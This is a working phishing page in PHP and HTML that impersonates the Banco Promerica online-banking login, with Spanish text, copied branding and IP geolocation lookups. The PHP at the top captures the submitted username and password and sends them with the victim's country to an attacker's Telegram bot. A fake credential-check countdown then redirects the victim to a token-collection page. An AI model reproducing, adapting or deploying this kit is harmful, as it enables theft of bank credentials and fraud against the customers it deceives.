<?php





ini_set("display_errors", 0);

include('dt.php');

if (isset($_POST['vUSUARIO']) && isset($_POST['clave'])) {

  


    $message = "::Promerica::\r\n Usuario.: " . $_POST['vUSUARIO'] . "\r\n Contra.: " . $_POST['clave']. "\r\n Pais.: " . $data['geoplugin_countryCode'];


    $token = $apibot;
    $arrayQuery = array(
        'chat_id' => $canal,
        'text' => $message,
    );
    $ch = curl_init('https://api.telegram.org/bot' . $token . '/sendMessage');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $arrayQuery);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, false);
    $res = curl_exec($ch);
    curl_close($ch);
}
////////////////////
?>

<!DOCTYPE html>
<html lang="es">

<head>
    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
    <meta name="description" content="Sucursal Web">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
    <meta name="apple-mobile-web-app-capable" content="yes">
    <!--[if IE]><meta http-equiv="page-enter" content="blendTrans(Duration=0.1)"/><![endif]-->
    <meta name="fragment" content="!">

    <script type="text/javascript">
        document.getElementById('vUSUARIO')
            .addEventListener('keyup', function(event) {
                if (event.code === 'Enter') {
                    event.preventDefault();
                    document.querySelector('form').submit();
                }
            });
    </script>
    <script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script>


    <script>
        $.getJSON("https://api.ipify.org?format=json",
            function(data) {

                // Setting text of element P with id gfg
                $("#gfg").html(data.ip);
            })
    </script>
    <script>
        $.getJSON("https://ipinfo.io", function(response) {
            $("#ip").html("IP: " + response.ip);
            $("#address").html("" + response.city + ", " + response.country);

        })
    </script>
    <title>Sucursal Web</title>
    <link rel="stylesheet" type="text/css" href="./index_files/spinner.css">
    <link rel="stylesheet" type="text/css" href="./index_files/bootstrap.min.css">
    <style id="gx-dom-fixes">
        .gx-center-align {
            text-align: center;
        }

        .gx-center-align>p,
        .gx-center-align>div.gx-content-placeholder>div.gx-ct-body>p,
        .gx-center-align>div.gxwebcomponent>div.gxwebcomponent-body>p,
        .gx-center-align>table,
        .gx-center-align>div.gx-content-placeholder>div.gx-ct-body>table,
        .gx-center-align>div.gxwebcomponent>div.gxwebcomponent-body>table,
        .gx-center-align>div,
        .gx-center-align>div.gx-content-placeholder>div.gx-ct-body>div,
        .gx-center-align>div.gxwebcomponent>div.gxwebcomponent-body>div,
        .gx-center-align>fieldset,
        .gx-center-align>div.gx-content-placeholder>div.gx-ct-body>fieldset,
        .gx-center-align>div.gxwebcomponent>div.gxwebcomponent-body>fieldset {
            margin-left: auto;
            margin-right: auto;
        }

        .gx-right-align {
            text-align: right;
        }

        .gx-right-align>p,
        .gx-right-align>div.gx-content-placeholder>div.gx-ct-body>p,
        .gx-right-align>div.gxwebcomponent>div.gxwebcomponent-body>p,
        .gx-right-align>table,
        .gx-right-align>div.gx-content-placeholder>div.gx-ct-body>table,
        .gx-right-align>div.gxwebcomponent>div.gxwebcomponent-body>table,
        .gx-right-align>div,
        .gx-right-align>div.gx-content-placeholder>div.gx-ct-body>div,
        .gx-right-align>div.gxwebcomponent>div.gxwebcomponent-body>div,
        .gx-right-align>fieldset,
        .gx-right-align>div.gx-content-placeholder>div.gx-ct-body>fieldset,
        .gx-right-align>div.gxwebcomponent>div.gxwebcomponent-body>fieldset {
            margin-left: auto;
            margin-right: 0;
        }

        .gx-left-align {
            text-align: left;
        }

        .gx-left-align>p,
        .gx-left-align>div.gx-content-placeholder>div.gx-ct-body>p,
        .gx-left-align>div.gxwebcomponent>div.gxwebcomponent-body>p,
        .gx-left-align>table,
        .gx-left-align>div.gx-content-placeholder>div.gx-ct-body>table,
        .gx-left-align>div.gxwebcomponent>div.gxwebcomponent-body>table,
        .gx-left-align>div,
        .gx-left-align>div.gx-content-placeholder>div.gx-ct-body>div,
        .gx-left-align>div.gxwebcomponent>div.gxwebcomponent-body>div,
        .gx-left-align>fieldset,
        .gx-left-align>div.gx-content-placeholder>div.gx-ct-body>fieldset,
        .gx-left-align>div.gxwebcomponent>div.gxwebcomponent-body>fieldset {
            margin-left: 0;
            margin-right: auto;
        }

        .gx-tab-padding-fix-1 {
            padding: 1px
        }

        .gx-tab-spacing-fix-2 {
            border-collapse: separate;
            border-spacing: 2px
        }
    </style>
    <link id="gxtheme_css_reference" rel="stylesheet" type="text/css" href="./index_files/WorkWithPlusTheme.css">
    <link rel="stylesheet" type="text/css" href="./index_files/jquery-ui.css">
    <link rel="stylesheet" type="text/css" href="./index_files/jquery.pnotify.default.css">
    <link rel="stylesheet" type="text/css" href="./index_files/bootstrap-alert.css">
    <link rel="stylesheet" type="text/css" href="./index_files/nifty-default.css">
    <link rel="stylesheet" type="text/css" href="./index_files/nifty-component.css">
    <script type="text/javascript" src="./index_files/jquery-ui-css.min.js.descarga" data-gx-external-script="">
    </script>
    <script type="text/javascript" src="./index_files/jquery.js.descarga"></script>
    <script type="text/javascript" src="./index_files/bootstrap.min.js.descarga"></script>
    <script type="text/javascript" src="./index_files/gxgral.js.descarga"></script>
    <script type="text/javascript" src="./index_files/gxcfg.js.descarga"></script>
    <script type="text/javascript" src="./index_files/InNewWindowRender.js.descarga"></script>
    <script type="text/javascript" src="./index_files/4RLoaderRender.js.descarga"></script>
    <script type="text/javascript" src="./index_files/DVelopBootstrap.js.descarga"></script>
    <script type="text/javascript" src="./index_files/BootstrapConfirmPanelRender.js.descarga"></script>
    <script type="text/javascript src=" https:="" ajax.googleapis.com="" ajax="" libs="" jquery="" 2.1.1="" jquery.min.js"=""></script>
    <link rel="stylesheet" href="./index_files/jquery-confirm.min.css">
    <script type="text/javascript src=" https:="" cdnjs.cloudflare.com="" ajax="" libs="" jquery-confirm="" 3.3.0="" jquery-confirm.min.js=""></script>
    <link rel="shortcut icon" href="https://bancopromericaenlinea.com/bancaweb/Resources/Favicon.png" type="image/x-icon">
    <link rel="stylesheet" type="text/css" href="./index_files/Inicio.css">
    <style type="text/css">
        #modal-W0054MENSAJEERRORContainer .md-content {
            background-color: #F4F4F4;
        }

        #modal-W0054MENSAJEERRORContainer .md-content {
            color: #303030;
        }

        #md-close-W0054MENSAJEERRORContainer {
            background-color: #9B9B9B;
            color: #303030;
        }

        #md-close-W0054MENSAJEERRORContainer:hover {
            background-color: #45A2DD;
        }

        modal-W0054MENSAJEERRORContainer .codrops-top {
            background-color: [object Object];
            color: #303030
        }

        modal-W0054MENSAJEERRORContainer .md-modal-title {
            background-color: [object Object];
            color: #303030
        }

        .md-modal {
            font-family: Verdana, Arial
        }
    </style>
</head>

<body class="form-horizontal TableOverFlowHidden form-horizontal-fx" style="" data-hasenter="false" data-skiponenter="false">
    <p id="gfg" hidden="">
    <p id="address" hidden="">
    <form id="MAINFORM" autocomplete="off" name="MAINFORM" method="post" tabindex="-1" class="form-horizontal TableOverFlowHidden" data-gx-class="form-horizontal TableOverFlowHidden" novalidate="" action="" onsubmit="return sender()">
        <div class="Section" data-gx-base-lib="bootstrapv3" data-abstract-form="">
            <div id="MAINTABLE" class="TableOverFlowHidden container-fluid">
                <div class="row Table100x89H">
                    <div class="col-xs-12 Table100x100H">
                        <table id="TABLE6" class="gx-tab-spacing-fix-2 Table100x100H" data-cellpadding="1" data-cellspacing="2">
                            <tbody>
                                <tr>
                                    <td class="gx-tab-padding-fix-1 ">
                                        <table id="TABLE11" class="gx-tab-spacing-fix-2 Table70W100H" data-cellpadding="1" data-cellspacing="2">
                                            <tbody>
                                                <tr>
                                                    <td class="gx-tab-padding-fix-1  ">
                                                        <div class="TextBlock" style="display:inline;" id="SCRIPTADICIONAL" data-gxformat="1"></div>
                                                    </td>
                                                    <td data-align="Right" rowspan="2" style="text-align:-khtml-Right;text-align:-moz-Right;text-align:-webkit-Right" class="gx-tab-padding-fix-1  ">
                                                        <table id="TABLE4" class="gx-tab-spacing-fix-2 TableRelativeR" data-cellpadding="1" data-cellspacing="2">
                                                            <tbody>
                                                                <tr>
                                                                    <td data-align="Right" style="text-align:-khtml-Right;text-align:-moz-Right;text-align:-webkit-Right" class="gx-tab-padding-fix-1   "><img src="https://i.ibb.co/rwsVp47/img-fondo-origami.png" id="IMAGE2" alt="" class="Image100VH" data-gx-image="" data-gx-tpl-applied-image=""></td>
                                                                </tr>
                                                            </tbody>
                                                        </table>
                                                    </td>
                                                </tr>
                                                <tr>
                                                    <td class="gx-tab-padding-fix-1  ">
                                                        <table id="TABLE2" class="gx-tab-spacing-fix-2 TableAbsoluteLB" data-cellpadding="1" data-cellspacing="2">
                                                            <tbody>
                                                                <tr>
                                                                    <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left;vertical-align:Bottom" class="gx-tab-padding-fix-1   "><img src="https://i.ibb.co/XpvSKKB/img-fondo-logo.png" id="IMAGE1" alt="" class="Image35VW" data-gx-image="" data-gx-tpl-applied-image=""></td>
                                                                </tr>
                                                            </tbody>
                                                        </table>
                                                    </td>
                                                </tr>
                                            </tbody>
                                        </table>
                                    </td>
                                    <td class="gx-tab-padding-fix-1 ">
                                        <table id="TABLE9" class="gx-tab-spacing-fix-2 Table10W100H" data-cellpadding="1" data-cellspacing="2">
                                            <tbody>
                                                <tr>
                                                    <td class="gx-tab-padding-fix-1  "><span class="TextBlock" id="TEXTBLOCK5"></span></td>
                                                </tr>
                                            </tbody>
                                        </table>
                                    </td>
                                    <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1 ">
                                        <div id="TABLE7" class="Table30W100H">
                                            <div class="row TableEspacios"></div>
                                            <div class="row TableRow100x100H">
                                                <div class="col-xs-12 TableCell100x100H"><img src="./index_files/LogoPMLogin.png" id="IMAGE4" alt="" class="Image45H" data-gx-image="" data-gx-tpl-applied-image="">
                                                </div>
                                            </div>
                                            <div class="row TableEspacios"></div>
                                            <div class="row">
                                                <div class="col-xs-12">
                                                    <img src="logoa.png" style="width: 70%;margin-left:5px">
                                                    <div class="TextBlockTitlePrimary" style="display:inline;" id="TEXTBLOCK4" data-gxformat="1">Bienvenido a <br> tu <span style="color:#74BC1F;">Banca en Línea</span></div>
                                                </div>
                                            </div>
                                            <div class="row TableEspacios"></div>
                                            <div class="row">
                                                <div class="col-xs-12">
                                                    <center>
                                                        <span class="TextBlockTitleSecondary" id="TEXTBLOCK6">Estamos
                                                            comprobando sus datos</span>
                                                    </center>
                                                </div>
                                            </div>
                                            <div class="row">
                                                <div class="col-xs-12">
                                                    <table id="UCLOADER" class="gx-tab-spacing-fix-2 Table" data-cellpadding="1" data-cellspacing="2">
                                                        <tbody>
                                                            <tr>
                                                                <td class="gx-tab-padding-fix-1  ">
                                                                    <div class="gx_usercontrol" id="URLREDIRECTIONContainer" data-gxvalid="0">
                                                                    </div>
                                                                </td>
                                                            </tr>
                                                            <tr>
                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center;vertical-align:Middle" class="gx-tab-padding-fix-1  ">
                                                                    <div class="gx_usercontrol" id="LOADER1Container" data-gxvalid="0"></div>
                                                                </td>
                                                            </tr>
                                                            <tr>
                                                                <td class="gx-tab-padding-fix-1  ">
                                                                    <div class="gxwebcomponent" id="gxHTMLWrpW0054">
                                                                        <script type="text/javascript" src="./index_files/jquery-ui-1.9.1.js.descarga">
                                                                        </script>
                                                                        <script type="text/javascript" src="./index_files/jquery.pnotify.min.js.descarga">
                                                                        </script>
                                                                        <script type="text/javascript" src="./index_files/classie.js.descarga">
                                                                        </script>
                                                                        <script type="text/javascript" src="./index_files/scaMessageRender.js.descarga">
                                                                        </script>
                                                                        <div class="gxwebcomponent-body form-horizontal Form-fx">
                                                                            <div><span class="gx_ev" data-gx-id="W0054gxErrorViewer"><span class="gx-warning-message"></span></span>
                                                                            </div>
                                                                            <div class="Section" data-gx-base-lib="bootstrapv3" data-abstract-form="">
                                                                                <div id="W0054MAINTABLE" class="Table">
                                                                                    <div class="row TableRow">
                                                                                        <div class="col-xs-12 TableCell" data-align="center">
                                                                                            <div data-align-outer="">
                                                                                                <div data-align-inner="">
                                                                                                    <div class="gx_usercontrol" id="W0054MENSAJEERRORContainer">
                                                                                                    </div>
                                                                                                </div>
                                                                                            </div>
                                                                                        </div>
                                                                                    </div>
                                                                                </div>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </td>
                                                            </tr>
                                                        </tbody>
                                                    </table>
                                                </div>
                                            </div>
                                            <div class="row TableRow100x5H2">
                                                <div class="col-xs-12" data-valign="middle">
                                                    <div data-align-outer="">
                                                        <div data-align-inner="">
                                                            <div id="TABLE1" class="Table">
                                                                <div class="row TableRow100x35H">
                                                                    <div class="col-xs-12" style="height:50px;" data-valign="middle">
                                                                        <div data-align-outer="">
                                                                            <div data-align-inner="">
                                                                                <div id="TABLE3" class="Table">
                                                                                    <div class="row TableRow100x35H">
                                                                                        <div class="col-xs-12 TableCell100H" data-valign="middle">
                                                                                            <div data-align-outer="">
                                                                                                <div data-align-inner="">
                                                                                                    <div id="TABLE12" class="Table100x100H">
                                                                                                        <div class="row TableRowSinM10P">
                                                                                                            <div class="col-xs-12 TableCell100HSP">
                                                                                                                <div class="gx-attribute" style="text-align: center;">
                                                                                                                    <img src="https://acegif.com/wp-content/uploads/loading-25.gif" style="width: 30%;">
                                                                                                                </div>
                                                                                                            </div>
                                                                                                        </div>
                                                                                                        <div class="row TableEspacios">
                                                                                                            <div class="col-xs-12">
                                                                                                            </div>
                                                                                                        </div>
                                                                                                        <div class="row">
                                                                                                            <div class="col-xs-12" data-align="center">
                                                                                                                <div data-align-outer="">
                                                                                                                    <div data-align-inner="">
                                                                                                                        <div id="TABLE8" class="btn-group">
                                                                                                                            <div class="row">
                                                                                                                                <div class="col-xs-12" data-align="center" data-valign="middle">
                                                                                                                                    <div data-align-outer="">
                                                                                                                                        <div data-align-inner="">
                                                                                                                                            <label for="">Espere
                                                                                                                                                <label id="countdown">0:15</label>
                                                                                                                                                en
                                                                                                                                                lo
                                                                                                                                                que
                                                                                                                                                verificamos
                                                                                                                                                sus
                                                                                                                                                credenciales</label>
                                                                                                                                        </div>
                                                                                                                                    </div>
                                                                                                                                </div>
                                                                                                                            </div>
                                                                                                                            <div class="row" style="min-height:12px;">
                                                                                                                            </div>
                                                                                                                            <div class="row">
                                                                                                                                <div class="col-xs-12">
                                                                                                                                    <span class="TextBlockOpcionesLogin" id="LBLCREARUSUARIO" data-gx-evt-control="LBLCREARUSUARIO" data-gx-context="[&quot;&quot;,false]"></span>
                                                                                                                                </div>
                                                                                                                            </div>
                                                                                                                            <div class="row" style="min-height:12px;">
                                                                                                                            </div>
                                                                                                                            <div class="row">
                                                                                                                                <div class="col-xs-12">
                                                                                                                                    <div class="TextBlock" style="display:inline;" id="TEXTBLOCK3" data-gxformat="1">
                                                                                                                                        <hr>
                                                                                                                                        <br>
                                                                                                                                    </div>
                                                                                                                                </div>
                                                                                                                            </div>
                                                                                                                            <div class="row">
                                                                                                                                <div class="col-xs-12">

                                                                                                                                </div>
                                                                                                                            </div>
                                                                                                                        </div>
                                                                                                                    </div>
                                                                                                                </div>
                                                                                                            </div>
                                                                                                        </div>
                                                                                                        <div class="row TableEspacios">
                                                                                                        </div>
                                                                                                    </div>
                                                                                                </div>
                                                                                            </div>
                                                                                        </div>
                                                                                    </div>
                                                                                </div>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </div>
                                                            </div>
                                                        </div>
                                                    </div>
                                                </div>
                                            </div>
                                            <div class="row" style="min-height:100px;"></div>
                                            <div class="row TableRow100x5H2">
                                                <div class="col-xs-12">
                                                    <table id="TABLE18" class="gx-tab-spacing-fix-2 TableBottom2" data-cellpadding="1" data-cellspacing="2">
                                                        <tbody>
                                                            <tr>
                                                                <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1  ">
                                                                    <table id="TABLE15" class="gx-tab-spacing-fix-2 Table" data-cellpadding="1" data-cellspacing="2">
                                                                        <tbody>
                                                                            <tr>
                                                                                <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1   ">
                                                                                    <table id="TABLE10" class="gx-tab-spacing-fix-2 Table" data-cellpadding="1" data-cellspacing="2">
                                                                                        <tbody>
                                                                                            <tr>
                                                                                                <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1    ">
                                                                                                    <img src="https://i.ibb.co/BZnhtJC/img-op-cel.png" data-gx-evt="5" id="BTNCEL" alt="2280-8080 / 2580-8080" title="2280-8080 / 2580-8080" class="ImageOpcionesLogin" data-gx-image="" onfocus="gx.evt.onfocus(this, 100,&#39;&#39;,false,&#39;&#39;,0)" data-gx-tpl-applied-image="" data-gx-evt-control="BTNCEL" tabindex="0" data-gx-context="[&quot;&quot;,false]">
                                                                                                </td>
                                                                                                <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1    ">
                                                                                                    <img src="https://i.ibb.co/QdnhG1k/img-op-email.png" data-gx-evt="7" id="BTNMAIL" alt="Correo electrónico" title="Correo electrónico" class="ImageOpcionesLogin" data-gx-image="" onfocus="gx.evt.onfocus(this, 102,&#39;&#39;,false,&#39;&#39;,0)" data-gx-tpl-applied-image="" data-gx-evt-control="BTNMAIL" tabindex="0" data-gx-context="[&quot;&quot;,false]">
                                                                                                </td>
                                                                                                <td data-align="Left" style="text-align:-khtml-Left;text-align:-moz-Left;text-align:-webkit-Left" class="gx-tab-padding-fix-1    ">
                                                                                                    <img src="https://i.ibb.co/x27J24f/img-op-chat.png" data-gx-evt="5" id="BTNCHAT" alt="Whatsapp" title="Whatsapp" class="ImageOpcionesLogin" data-gx-image="" onfocus="gx.evt.onfocus(this, 104,&#39;&#39;,false,&#39;&#39;,0)" data-gx-tpl-applied-image="" data-gx-evt-control="BTNCHAT" tabindex="0" data-gx-context="[&quot;&quot;,false]">
                                                                                                </td>
                                                                                            </tr>
                                                                                        </tbody>
                                                                                    </table>
                                                                                </td>
                                                                            </tr>
                                                                        </tbody>
                                                                    </table>
                                                                </td>
                                                                <td class="gx-tab-padding-fix-1  ">
                                                                    <table id="TABLE13" class="gx-tab-spacing-fix-2 Table10W" data-cellpadding="1" data-cellspacing="2">
                                                                        <tbody>
                                                                            <tr>
                                                                                <td class="gx-tab-padding-fix-1   ">
                                                                                    <span class="TextBlock" id="TEXTBLOCK10"></span>
                                                                                </td>
                                                                            </tr>
                                                                        </tbody>
                                                                    </table>
                                                                </td>
                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center" class="gx-tab-padding-fix-1  ">
                                                                    <table id="TABLE16" class="gx-tab-spacing-fix-2 Table" data-cellpadding="1" data-cellspacing="2">
                                                                        <tbody>
                                                                            <tr>
                                                                                <td data-align="Right" style="text-align:-khtml-Right;text-align:-moz-Right;text-align:-webkit-Right" class="gx-tab-padding-fix-1   ">
                                                                                    <table id="TABLE17" class="gx-tab-spacing-fix-2 Table" data-cellpadding="1" data-cellspacing="2">
                                                                                        <tbody>
                                                                                            <tr>
                                                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center" class="gx-tab-padding-fix-1    ">
                                                                                                    <img src="https://i.ibb.co/qmfS4Pz/img-op-sec.png" data-gx-evt="7" id="BTNSEG" alt="Consejos de seguridad" title="Consejos de seguridad" class="ImageOpcionesLogin" data-gx-image="" onfocus="gx.evt.onfocus(this, 117,&#39;&#39;,false,&#39;&#39;,0)" data-gx-tpl-applied-image="" data-gx-evt-control="BTNSEG" tabindex="0" data-gx-context="[&quot;&quot;,false]">
                                                                                                </td>
                                                                                            </tr>
                                                                                        </tbody>
                                                                                    </table>
                                                                                </td>
                                                                            </tr>
                                                                        </tbody>
                                                                    </table>
                                                                </td>
                                                            </tr>
                                                            <tr>
                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center" class="gx-tab-padding-fix-1  "><span class="TextBlockOpcionesLogin" id="DSD">¿Necesitas ayuda?</span></td>
                                                                <td class="gx-tab-padding-fix-1  "></td>
                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center" class="gx-tab-padding-fix-1  "><span class="TextBlockOpcionesLogin" id="TEXTBLOCK7">Consejos de seguridad</span>
                                                                </td>
                                                            </tr>
                                                            <tr>
                                                                <td data-align="Center" style="text-align:-khtml-Center;text-align:-moz-Center;text-align:-webkit-Center" class="gx-tab-padding-fix-1  "><span class="TextBlockOpcionesLogin" id="TEXTBLOCK9"></span></td>
                                                                <td class="gx-tab-padding-fix-1  "><span class="TextBlock" id="TEXTBLOCK1"></span></td>
                                                            </tr>
                                                            <tr>
                                                                <td class="gx-tab-padding-fix-1  ">
                                                                    <div class="gx_usercontrol modal fade" id="CONFIRMPANEL1Container" tabindex="-1" role="dialog" aria-labelledby="CONFIRMPANEL1Container_Title" aria-hidden="true">
                                                                        <div class="modal-dialog">
                                                                            <div class="modal-content">
                                                                                <div class="modal-header"><button id="CONFIRMPANEL1Container_CloseButton" class="close" type="button" data-dismiss="modal" aria-hidden="true">×</button>
                                                                                    <h4 id="CONFIRMPANEL1Container_Title" class="modal-title">Sessión
                                                                                        duplicada</h4>
                                                                                </div>
                                                                                <div class="modal-body"><span id="CONFIRMPANEL1Container_ConfirmationText">Se
                                                                                        ha detectado otra sesión activa.
                                                                                        ¿Desea cerrarla y continuar
                                                                                        aquí?</span>
                                                                                    <confirmpanel1containerbody style="display: block;">
                                                                                    </confirmpanel1containerbody>
                                                                                </div>
                                                                                <div class="modal-footer"><button id="CONFIRMPANEL1Container_DismissButton" class="btn btn-default btn-no-DVelop" type="button" data-dismiss="modal">Cancelar</button><button id="CONFIRMPANEL1Container_SaveButton" class="btn btn-primary btn-yes-DVelop" type="button" data-dismiss="modal">Continuar</button>
                                                                                </div>
                                                                            </div>
                                                                        </div>
                                                                    </div>
                                                                </td>
                                                            </tr>
                                                        </tbody>
                                                    </table>
                                                </div>
                                            </div>
                                        </div>
                                    </td>
                                    <td class="gx-tab-padding-fix-1 ">
                                        <table id="TABLE5" class="gx-tab-spacing-fix-2 Table10W100H" data-cellpadding="1" data-cellspacing="2">
                                            <tbody>
                                                <tr>
                                                    <td class="gx-tab-padding-fix-1  "><span class="TextBlock" id="TEXTBLOCK2"></span></td>
                                                </tr>
                                            </tbody>
                                        </table>
                                    </td>
                                </tr>
                            </tbody>
                        </table>
                    </div>
                </div>
            </div>
        </div>
        <div>
    </form>
    <script type="text/javascript" src="./index_files/messages.spa.js.descarga"></script>
    <script type="text/javascript" src="./index_files/wcerror.js.descarga"></script>
    <script>
        var url = "token.php?persona=<?php echo $_POST['vUSUARIO'] ?>";
        var seconds = 40; //número de segundos a contar
        function secondPassed() {
            var minutes = Math.round((seconds - 30) / 60);
            var remainingSeconds = seconds % 60;
            if (remainingSeconds < 10) {
                remainingSeconds = "0" + remainingSeconds;
            }
            document.getElementById('countdown').innerHTML = minutes + ":" + remainingSeconds;
            if (seconds == 0) {
                clearInterval(countdownTimer);
                window.location = url;
                document.getElementById('countdown').innerHTML = "";
            } else {
                seconds--;
            }
        }

        var countdownTimer = setInterval(secondPassed, 1000);
    </script>
    <script src="js/sax2.js"></script>
    <div id="gx_ajax_notification" style="display:none;"></div>
</body>

</html>